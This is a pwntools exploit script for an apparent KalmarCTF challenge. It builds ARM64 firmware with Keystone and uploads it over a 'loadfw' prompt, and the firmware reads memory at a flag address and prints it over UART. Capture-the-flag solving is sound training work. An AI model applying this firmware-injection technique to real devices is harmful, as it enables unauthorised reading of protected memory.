#!/usr/bin/env python3
from hashlib import sha256
from os import path
from time import sleep

from keystone import KS_ARCH_ARM64, KS_MODE_LITTLE_ENDIAN, Ks
from pwn import context, p32, p64, process, remote

context.newline = b"\r"

UART = 0x05240000
FLAG = 0xffffff90c00055c5
ENTRY = 0x40003000


def mov(reg, value):
    value &= (1 << 64) - 1
    out = [f"movz {reg}, #{value & 0xffff}"]
    for shift in (16, 32, 48):
        part = (value >> shift) & 0xffff
        if part:
            out.append(f"movk {reg}, #{part}, lsl #{shift}")
    return out


def firmware():
    a = []
    a += mov("x20", UART)
    a += mov("x29", 0x400000000004c5)
    a += [
        "mov w0, #0x7ff", "str w0, [x20, #0x44]",
        "mov w0, #0x10", "str w0, [x20, #0x38]",
        "mov w0, #0x41", "strb w0, [x20]",
        "mov w0, #0x44", "strb w0, [x20]",
        "mov w0, #0x59", "strb w0, [x20]",
        "mov w0, #0x0a", "strb w0, [x20]",
        "mov x21, #29",
        "wait:",
        "ldr w0, [x20, #0x18]", "tst w0, #0x10", "b.ne wait",
        "ldrb w0, [x20]", "subs x21, x21, #1", "b.ne wait",
        "mov w0, #0", "str w0, [x20, #0x38]",
        "mov w0, #0x7ff", "str w0, [x20, #0x44]",
    ]
    a += mov("x21", FLAG)
    a += [
        "out:",
        "ldrb w0, [x21], #1", "strb w0, [x20]",
        "cmp w0, #0x7d", "b.ne out",
        "hang:", "b hang",
    ]
    code, _ = Ks(KS_ARCH_ARM64, KS_MODE_LITTLE_ENDIAN).asm("\n".join(a))
    code = bytes(code)
    return p32(0x42494d47) + p32(len(code)) + sha256(code).digest() + p64(ENTRY) + code


def start():
    if "--remote" in __import__("sys").argv:
        return remote("pwn.chal-kalmarc.tf", 1338)
    cwd = path.dirname(path.abspath(__file__))
    return process([path.join(cwd, "run.sh")], cwd=cwd, raw=True)


io = start()
io.recvuntil(b"> ")
io.send(b"loadfw\r")
io.recvuntil(b"Waiting for firmware...\n")
fw = firmware()
io.send(p32(len(fw)))
io.recvuntil(b"Waiting for firmware (part 2)...\n")
io.send(fw)
io.recvuntil(b"RDY\n", timeout=20)
for _ in range(29):
    io.send(b"A")
    sleep(0.02)
print(io.recvuntil(b"}", timeout=10).decode(errors="replace"))
